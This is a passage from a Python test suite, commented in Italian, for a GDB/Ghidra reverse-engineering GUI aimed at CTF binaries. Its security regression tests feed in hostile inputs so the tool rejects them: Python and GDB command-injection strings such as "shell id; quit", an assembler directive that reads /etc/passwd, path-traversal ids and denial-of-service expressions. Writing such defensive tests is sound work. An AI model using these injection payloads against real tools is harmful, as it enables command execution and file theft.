        self.assertIn("break URLDownloadToFileA", cmds_pe)

    def test_project_bookmarks_patch_undo_redo_and_kitsune_bundle(self) -> None:
        mapper = AddressMapper()
        db = ProjectDB(self.tmp_path / "conf_ess", mapper)
        db.load_for_binary("ctf_target", mapper=mapper)

        # 1. Bookmarks persistenti
        db.set_bookmark(0x401200, "check_flag")
        db.set_bookmark(0x401300, "xor_loop")
        self.assertEqual(db.get_bookmark(0x401200), "check_flag")
        db.remove_bookmark(0x401300)
        self.assertEqual(db.get_bookmark(0x401300), "")

        # 2. Patch Undo / Redo
        db.upsert_patch(0x401200, b"\x90\x90", "nop")
        db.upsert_patch(0x401210, b"\xeb\x04", "jmp +4")
        self.assertEqual(len(db.patches), 2)
        self.assertTrue(db.can_undo_patch())
        self.assertTrue(db.undo_patch())
        self.assertEqual(len(db.patches), 1)
        self.assertTrue(db.can_redo_patch())
        self.assertTrue(db.redo_patch())
        self.assertEqual(len(db.patches), 2)

        # 3. Export & Import bundle .kitsune
        db.set_comment(0x401200, "bypass qui")
        bundle_fp = self.tmp_path / "analysis.kitsune"
        db.export_project_bundle(bundle_fp, extra_structs=[{"name": "Player", "fields": []}])
        self.assertTrue(bundle_fp.is_file())

        db2 = ProjectDB(self.tmp_path / "conf_ess_2", mapper)
        db2.load_for_binary("ctf_target", mapper=mapper)
        imported = db2.import_project_bundle(bundle_fp)
        self.assertEqual(db2.get_bookmark(0x401200), "check_flag")
        self.assertEqual(db2.get_comment(0x401200), "bypass qui")
        self.assertEqual(len(db2.patches), 2)
        self.assertEqual(len(imported.get("structs", [])), 1)

    def test_safe_eval_re_expression_calculator(self) -> None:
        from other_tools.tools_core import safe_eval_re_expression

        self.assertEqual(safe_eval_re_expression("0x401000 + 0x20"), 0x401020)
        self.assertEqual(safe_eval_re_expression("(0x5a ^ 0x33) << 1"), (0x5A ^ 0x33) << 1)
        self.assertEqual(safe_eval_re_expression("rol32(0x12345678, 8)"), 0x34567812)
        self.assertEqual(safe_eval_re_expression("bswap32(0x12345678)"), 0x78563412)
        self.assertEqual(safe_eval_re_expression("$rax + 0x10", regs={"rax": "0x1000"}), 0x1010)
        for bad_expr in (
            "__import__('os').system('echo nope')",
            "1 << 999999999",
            "(2**100)**100",
            "1 << -1",
            "1 >> -2",
            "2 ** 129",
            "1 / 0",
            "1 % 0",
            "1 + " * 80 + "1",
        ):
            with self.assertRaises(ValueError, msg=f"Should reject {bad_expr!r}"):
                safe_eval_re_expression(bad_expr)

    def test_security_and_qt_controller_regressions(self) -> None:
        import os
        import struct
        from gdb_backend.controller import GdbController
        from other_tools.i18n import Translator
        from other_tools.tools_core import build_data_inspector_report
        from static_engine.cpp_struct_engine import StructDef, StructManager
        from static_engine.project_db import WatchpointEntry

        # 1. StructDef.from_spec_text (incluso cstr) + StructManager save/decode/delete
        sdef = StructDef.from_spec_text("Player", ["0x00 i32 hp", "0x04 f32 speed", "0x08 cstr name"])
        self.assertEqual(sdef.name, "Player")
        self.assertEqual(len(sdef.fields), 3)
        self.assertEqual(sdef.total_size, 0x28)
        with self.assertRaises(ValueError):
            StructDef.from_spec_text("BadNeg", ["-0x4 i32 x"])
        with self.assertRaises(ValueError):
            StructDef.from_spec_text("TooBig", ["0x20000 i32 x"])

        sm = StructManager(self.tmp_path / "conf_structs_reg")
        sm.save_struct(sdef)
        self.assertIsNotNone(sm.get("Player"))
        raw = struct.pack("<if", 100, 2.5) + b"Kitsune\x00" + b"\x00" * 24
        rows = sm.decode_struct(sdef, raw, 0x404000)
        self.assertEqual(len(rows), 3)
        self.assertEqual(rows[0]["offset"], 0)
        self.assertEqual(rows[0]["addr"], 0x404000)
        self.assertIn("100", rows[0]["value"])
        self.assertIn("raw_hex", rows[0])
        self.assertIn("Kitsune", rows[2]["value"])
        self.assertTrue(sm.delete_struct("Player"))
        self.assertIsNone(sm.get("Player"))

        # 2. GdbController API + nessun send_prog_input o delete globale in gdb_controller.py
        repo_root = Path(__file__).resolve().parent.parent
        self.assertTrue(hasattr(GdbController, "send_program_input"))
        gdb_ctrl_src = (repo_root / "ui_qt" / "gdb_controller.py").read_text(encoding="utf-8")
        self.assertNotIn("send_prog_input", gdb_ctrl_src)
        self.assertNotIn('send_raw("delete")', gdb_ctrl_src)
        self.assertNotIn("send_raw('delete')", gdb_ctrl_src)

        # 3. Watchpoint sanitization contro GDB command injection
        wp = WatchpointEntry(expr="*0x404000\nshell id; quit", mode="access", size=4)
        cmd = wp.to_gdb_command()
        self.assertNotIn("\n", cmd)
        self.assertNotIn(";", cmd)

        # 4. Data Inspector rispetta la lingua passata via tr=Translator("en")
        rep_en = build_data_inspector_report(
            raw_bytes=b"\x01\x00\x00\x00\x00\x00\x00\x00",
            static_addr=0x404000,
            runtime_addr=0x404000,
            name="flag",
            orig_name="flag",
            section=".data",
            kind="DATA",
            size=8,
            is_func_ptr=False,
            accesses=[],
            tr=Translator("en"),
        )
        self.assertFalse(any("NON è" in ln for ln in rep_en["does_not"]))

        # 5. install.sh deve essere eseguibile
        self.assertTrue(os.access(repo_root / "install.sh", os.X_OK))

    def test_deep_security_and_pie_sync_regressions(self) -> None:
        from ghidra_backend.decompiler import GhidraDecompiler, GhidraProfile, GhidraProfileManager
        from other_tools.gef_engine import GefEngine
        from other_tools.tools_core import extract_pie_base_from_vmmap, parse_vmmap_line
        from other_tools.unpacker_engine import UnpackerEngine
        from static_engine.asm_patcher import AsmPatcher

        repo_root = Path(__file__).resolve().parent.parent

        # 1. GEF telescope: expr malevola con {} e apici non deve rompere/iniettare Python
        cmd_tel = GefEngine.build_gdb_telescope_command("$rsp' + {__import__('os').system('id')}")
        self.assertNotIn("f'🔭 Telescope @ $rsp", cmd_tel)
        self.assertIn("'🔭 Telescope @ ' + ", cmd_tel)

        # 2. AsmPatcher: blocca direttive assembler (.incbin, .fill, newline, ;)
        for bad_asm in (
            '.incbin "/etc/passwd"',
            ".fill 999999999, 1, 0",
            "nop\n.byte 0x90",
            "nop; .section .evil",
        ):
            ok_a, msg_a = AsmPatcher.assemble(bad_asm)
            self.assertFalse(ok_a, f"Should reject assembler directive: {bad_asm!r}")
            self.assertIsInstance(msg_a, str)

        # 3. Ghidra cache & profile_id path traversal protection
        dummy_bin = self.tmp_path / "dummy.elf"
        dummy_bin.write_bytes(b"\x7fELF" + b"\x00" * 64)
        cache_dir = self.tmp_path / "gh_cache"
        cpath, _sha = GhidraDecompiler.cache_path_for_binary(str(dummy_bin), cache_dir, profile_id="../../etc/evil")
        self.assertEqual(cpath.resolve().parent, cache_dir.resolve())
        self.assertNotIn("..", cpath.name)

        gpm = GhidraProfileManager(self.tmp_path / "gh_profs")
        saved_p = gpm.upsert(GhidraProfile(profile_id="../../escape", name="Evil", description=""))
        self.assertNotIn("/", saved_p.profile_id)
        self.assertNotIn("..", saved_p.profile_id)

        # 4. AddressMapper: PE Optional Header troncato solleva ValueError pulito (non struct.error)
        trunc_pe = bytearray(0x80)
        trunc_pe[0:2] = b"MZ"
        trunc_pe[0x3C:0x40] = (0x40).to_bytes(4, "little")
        trunc_pe[0x40:0x44] = b"PE\x00\x00"
        trunc_pe[0x58:0x5A] = (0x20B).to_bytes(2, "little")  # PE32+ magic ma troncato
        am = AddressMapper()
        with self.assertRaises(ValueError):
            am.load_binary("truncated.exe", raw_bytes=bytes(trunc_pe))

        # 5. UnpackerEngine: file_offset assurdo (2 GB) ignorato senza OOM
        out_unp = self.tmp_path / "unpacked.bin"
        ok_u, _msg_u, written_u = UnpackerEngine.rebuild_unpacked_binary(
            str(dummy_bin),
            str(out_unp),
            [(".evil", 0x7FFFFFFF, b"\x90\x90"), (".text", 0x10, b"\x90\x90")],
        )
        self.assertTrue(ok_u)
        self.assertEqual(written_u, 2)
        self.assertLess(out_unp.stat().st_size, 4096)

        # 6. PIE base extraction & vmmap parser (sia 5 colonne sia 6 colonne GDB >= 11)
        vmmap_6 = [
            "      Start Addr           End Addr       Size     Offset  Perms  objfile",
            "  0x555555554000     0x555555555000     0x1000        0x0  r--p   /tmp/ctf_pie",
            "  0x555555555000     0x555555556000     0x1000     0x1000  r-xp   /tmp/ctf_pie",
            "  0x7ffff7dd5000     0x7ffff7dfd000    0x28000        0x0  r--p   /usr/lib64/libc.so.6",
        ]
        vmmap_5 = [
            "  0x555555554000     0x555555555000     0x1000        0x0  /tmp/ctf_pie",
        ]
        self.assertEqual(extract_pie_base_from_vmmap(vmmap_6, "/tmp/ctf_pie", "ctf_pie"), 0x555555554000)
        self.assertEqual(extract_pie_base_from_vmmap(vmmap_5, "/tmp/ctf_pie", "ctf_pie"), 0x555555554000)
        p5 = parse_vmmap_line(vmmap_5[0])
        self.assertIsNotNone(p5)
        self.assertEqual(p5[4], "")
        self.assertEqual(p5[5], "/tmp/ctf_pie")

        # 7. Verifica regressioni nei controller Qt & installer
        gh_src = (repo_root / "ui_qt" / "ghidra_controller.py").read_text(encoding="utf-8")
        an_src = (repo_root / "ui_qt" / "analysis_controller.py").read_text(encoding="utf-8")
        mw_src = (repo_root / "ui_qt" / "main_window.py").read_text(encoding="utf-8")
        qi_src = (repo_root / "other_tools" / "qt_installer.py").read_text(encoding="utf-8")
        self.assertIn("is_pie=is_pie", gh_src)
        self.assertIn("html.escape(", gh_src)
        self.assertNotIn("rip_target", an_src)
        self.assertIn("rip_rel_addr", an_src)
        self.assertIn("func_names_by_addr.clear()", an_src)
        self.assertNotIn('subprocess.run(["ldd"', mw_src)
        self.assertNotIn("skip_var", qi_src)

    def test_anti_malware_isolation_and_spoof_resistance(self) -> None:
        import queue as _q
        from errors.catalog import inspect_elf_dependencies_static
        from gdb_backend.controller import GdbController
        from other_tools.mem_scanner import MemScanEngine
        from static_engine.cpp_struct_engine import CppDemangler

        repo_root = Path(__file__).resolve().parent.parent

        # 1. Zero esecuzione di `ldd` nell'intera app (previene RCE via PT_INTERP malevolo)
        cat_src = (repo_root / "errors" / "catalog.py").read_text(encoding="utf-8")
        mw_src = (repo_root / "ui_qt" / "main_window.py").read_text(encoding="utf-8")
        gdb_src = (repo_root / "ui_qt" / "gdb_controller.py").read_text(encoding="utf-8")
        self.assertNotIn('shutil.which("ldd")', cat_src)
        self.assertNotIn('["ldd"', mw_src)
        # Verifica statica su un ELF di sistema (es. /bin/true o /usr/bin/env)
        sys_elf = "/usr/bin/env" if Path("/usr/bin/env").is_file() else "/bin/sh"
        if Path(sys_elf).is_file():
            dep = inspect_elf_dependencies_static(sys_elf)
            self.assertFalse(dep["suspicious_interp"])
            self.assertTrue(bool(dep["interpreter"]) or isinstance(dep["resolved"], list))

        # 2. Hardening GDB: auto-load off, startup-with-shell off, env scrubbing, bounded queue anti-flood
        self.assertIn("set auto-load off", GdbController.SAFE_GDB_BASE_ARGS)
        self.assertIn("set startup-with-shell off", GdbController.SAFE_GDB_BASE_ARGS)
        self.assertIn("SSH_AUTH_SOCK", GdbController.SENSITIVE_INFERIOR_ENV_VARS)
        q_small: _q.Queue = _q.Queue(maxsize=2)
        for i in range(10):
            GdbController._safe_queue_put(q_small, f"line-{i}")
        self.assertEqual(q_small.qsize(), 2)

        # 3. Safe Static-First Mode & `starti` (nessun auto-run all'apertura, stop prima di .init_array)
        self.assertNotIn("self._gdb_restart()", mw_src)
        self.assertIn('self.gdb.send_raw("starti")', gdb_src)

        # 4. Per-session random markers (anti marker-spoofing) + rebuild path pinning
        ms1, ms2 = MemScanEngine(), MemScanEngine()
        self.assertNotEqual(ms1.MARKER_START, ms2.MARKER_START)
        self.assertIn("_pending_rebuild_out_path", gdb_src)
        self.assertNotIn('pl.get("out_path"', gdb_src)

        # 5. Demangler C++ rifiuta simboli > 512 char o con newline (anti-DoS / batch shift)
        self.assertFalse(CppDemangler.is_mangled("_Z" + "a" * 600))
        self.assertFalse(CppDemangler.is_mangled("_Z4test\n_Z5evil"))

        # 6. ProjectDB rifiuta patch_hex corrotto/malevolo nel bundle .kitsune e sanitizza _safe_name
        mapper = AddressMapper()
        db = ProjectDB(self.tmp_path / "conf_mal_bundle", mapper)
        db.load_for_binary("../../evil_bin", mapper=mapper)
        self.assertNotIn("..", db._safe_name())
        bad_bundle = self.tmp_path / "bad.kitsune"
        bad_bundle.write_text(
            '{"patches": [{"addr": "0x401000", "patch_hex": "ZZZZ", "label": "bad"}, '
            '{"addr": "0x401010", "patch_hex": "9090", "label": "ok"}]}',
            encoding="utf-8",
        )
        db.import_project_bundle(bad_bundle)
        self.assertEqual(len(db.patches), 1)
        self.assertEqual(db.patches[0].patch_hex, "9090")

    def test_ghidra_exact_sync_rename_calc_and_cfg_context(self) -> None:
        from ghidra_backend.decompiler import GhidraDecompiler

        # 1. Costruisci una funzione sintetica con setup `lea` prima di `call` e `mov` prima di `cmp` + `jne`
        sp = StaticProgram(binary_path="syn_sync", is_pie=False, entry_addr=0x401000, arch="x86_64", is_stripped=False)
        insns = [
            InsnRecord(0x401000, "0x401000", 7, b"\x00" * 7, "lea", "rdi, [rip+0x200]", "lea rdi, [rip+0x200]", ".text", 0x401000, "seq", next_addr=0x401007),
            InsnRecord(0x401007, "0x401007", 5, b"\x00" * 5, "call", "0x401200 <puts>", "call 0x401200 <puts>", ".text", 0x401000, "call", target_addr=0x401200, next_addr=0x40100C),
            InsnRecord(0x40100C, "0x40100c", 3, b"\x00" * 3, "mov", "eax, DWORD PTR [rbp-0x4]", "mov eax, DWORD PTR [rbp-0x4]", ".text", 0x401000, "seq", next_addr=0x40100F),
            InsnRecord(0x40100F, "0x40100f", 3, b"\x00" * 3, "cmp", "eax, 0x42", "cmp eax, 0x42", ".text", 0x401000, "seq", next_addr=0x401012),
            InsnRecord(0x401012, "0x401012", 2, b"\x00" * 2, "jne", "0x401020", "jne 0x401020", ".text", 0x401000, "cond", target_addr=0x401020, next_addr=0x401014),
            InsnRecord(0x401014, "0x401014", 1, b"\xc3", "ret", "", "ret", ".text", 0x401000, "ret", next_addr=None),
        ]
        for ins in insns:
            sp.insns_by_addr[ins.addr] = ins
        sp.functions_by_addr[0x401000] = FunctionRecord(
            0x401000, 0x401015, "main", ".text", insn_addrs=[i.addr for i in insns]
        )
        sp.finalize_indices()

        gh_fn = {
            "name": "main",
            "rel_start": "0x401000",
            "rel_start_int": 0x401000,
            "lines": [
                {"t": "int main(void) {", "a": []},
                {"t": '  puts("hello");', "a": ["0x401000", "0x401007"]},
                {"t": "  if (var_0 == 0x42) {", "a": ["0x40100c", "0x401012"]},  # nota: 0x40100f (cmp) è tra mov e jne!
                {"t": "    return 0;", "a": ["0x401014"]},
                {"t": "  }", "a": []},
                {"t": "}", "a": []},
            ],
        }

        # C -> Disasm: la chiamata C deve centrare ESATTAMENTE su `call` (0x401007), NON su `lea` (0x401000)!
        self.assertEqual(GhidraDecompiler.find_best_addr_for_c_line(gh_fn, 2, 2, static_prog=sp), 0x401007)
        # C -> Disasm: l'if C deve centrare ESATTAMENTE su `cmp` (0x40100f), NON su `mov` (0x40100c)!
        self.assertEqual(GhidraDecompiler.find_best_addr_for_c_line(gh_fn, 3, 3, static_prog=sp), 0x40100F)
        # Disasm -> C: cliccando `cmp` (0x40100f) o `lea` setup (0x401000) deve selezionare la riga esatta (non quella sopra)!
        self.assertEqual(GhidraDecompiler.find_c_line_for_addr(gh_fn, 0x40100F, static_prog=sp), 3)
        self.assertEqual(GhidraDecompiler.find_c_line_for_addr(gh_fn, 0x401007, static_prog=sp), 2)
        self.assertEqual(GhidraDecompiler.find_c_line_for_addr(gh_fn, 0x401000, static_prog=sp), 2)

        # 2. Verifica statica regressioni su Calcolatrice, Rinomina, Selezione C, NoWrap/findBlockByNumber e Cambio Contesto CFG
        repo_root = Path(__file__).resolve().parent.parent
        ed_src = (repo_root / "ui_qt" / "essential_dialogs.py").read_text(encoding="utf-8")
        gh_src = (repo_root / "ui_qt" / "ghidra_controller.py").read_text(encoding="utf-8")
        mw_src = (repo_root / "ui_qt" / "main_window.py").read_text(encoding="utf-8")
        gdb_src = (repo_root / "ui_qt" / "gdb_controller.py").read_text(encoding="utf-8")
        self.assertIn("_i32, _i64, safe_eval_re_expression", ed_src)
        self.assertIn("move_cursor=False", gh_src)
        self.assertIn("apply_to_c_code", gh_src)
        self.assertNotIn("findBlockByLineNumber", gh_src)
        self.assertIn("findBlockByNumber", gh_src)
        self.assertIn("LineWrapMode.NoWrap", mw_src)
        self.assertIn("format_static_insn", mw_src)
        self.assertIn("self._refresh_cfg_for_addr(st_rip)", gdb_src)

        # 3. Se Qt6 è disponibile, verifica dal vivo che EvalCalcQtDialog popoli TUTTI e 6 i campi (inclusi Signed, Binary, ASCII, LE)
        if is_qt6_available():
            from PySide6.QtWidgets import QApplication
            from other_tools.i18n import Translator
            from ui_qt.essential_dialogs import EvalCalcQtDialog

            app = QApplication.instance() or QApplication([])
            dlg = EvalCalcQtDialog(None, Translator("it"), regs={"rax": "0x4142"})
            dlg.expr_ed.setText("$rax + 1")
            app.processEvents()
            self.assertIn("0x4143", dlg.out_hex.text())
            self.assertEqual(dlg.out_udec.text(), str(0x4143))
            self.assertIn("i64=16707", dlg.out_sdec.text())
            self.assertTrue(bool(dlg.out_bin.text().strip()))
            self.assertIn("CA", dlg.out_ascii.text())
            self.assertEqual(dlg.out_le.text(), "43 41")
            self.assertEqual(dlg.lbl_err.text(), "")
            dlg.close()

            # 4. Verifica colorazione CFG (ASM & C) e selezione riga esatta nel grafo CFG
            from static_engine.cfg_engine import CfgBuilder
            from ui_qt.cfg_widget import CfgQtWidget, format_asm_line_html, format_c_line_html

            asm_h = format_asm_line_html("0x40100f", "cmp eax, 0x42", theme_name="dark")
            self.assertIn("cmp", asm_h)
            self.assertIn("color:", asm_h)
            c_h = format_c_line_html('if (x == 0x42) puts("<ok>");', theme_name="dark")
            self.assertIn("&lt;ok&gt;", c_h)

            cfg_obj = CfgBuilder.build_for_function(0x401000, sp, None, ghidra_func=gh_fn)
            cfg_w = CfgQtWidget(Translator("it"), theme_name="dark", font_size=10)
            cfg_w.set_cfg(cfg_obj, rip_addr=0x401007)
            self.assertTrue(cfg_w.select_address(0x40100F, center=True))
            self.assertEqual(cfg_w.selected_addr, 0x40100F)
            self.assertTrue(len(cfg_w._selected_items) >= 1)
            cfg_w.close()

    def test_qt6_installer_os_detection_and_elevation(self) -> None:
        from other_tools.qt_installer import build_elevated_command, detect_os_qt6_plan

        # Fedora (dnf -y)
        p_fed = detect_os_qt6_plan(
            os_release={"ID": "fedora", "PRETTY_NAME": "Fedora Linux 43"},
            which_fn=lambda c: "/usr/bin/dnf" if c == "dnf" else None,
            platform_str="linux",
        )
        self.assertEqual(p_fed.pkg_manager, "dnf")
        self.assertIn("-y", p_fed.cmd)
        self.assertTrue(p_fed.needs_root)
        self.assertIn("sudo dnf install -y python3-pyside6", p_fed.manual_cmd)

        # Ubuntu / Debian (apt-get -y)
        p_deb = detect_os_qt6_plan(
            os_release={"ID": "ubuntu", "ID_LIKE": "debian", "PRETTY_NAME": "Ubuntu 24.04"},
            which_fn=lambda c: "/usr/bin/apt-get" if c == "apt-get" else None,
            platform_str="linux",
        )
        self.assertEqual(p_deb.pkg_manager, "apt-get")
        self.assertTrue(p_deb.needs_root)
        self.assertIn("apt-get install -y", p_deb.manual_cmd)

        # Arch (pacman --noconfirm)
        p_arch = detect_os_qt6_plan(
            os_release={"ID": "arch", "PRETTY_NAME": "Arch Linux"},
            which_fn=lambda c: "/usr/bin/pacman" if c == "pacman" else None,
            platform_str="linux",
        )
        self.assertEqual(p_arch.pkg_manager, "pacman")
        self.assertIn("--noconfirm", p_arch.cmd)

        # Elevation via pkexec + graceful fallback without pkexec
        cmd_pk, err_pk = build_elevated_command(p_fed, which_fn=lambda c: "/usr/bin/pkexec" if c == "pkexec" else None)
        self.assertEqual(err_pk, "")
        self.assertIsNotNone(cmd_pk)
        self.assertEqual(cmd_pk[0], "/usr/bin/pkexec")

        cmd_none, err_none = build_elevated_command(p_fed, which_fn=lambda _c: None)
        self.assertIsNone(cmd_none)
        self.assertIn("sudo dnf install -y", err_none)


if __name__ == "__main__":
    unittest.main()
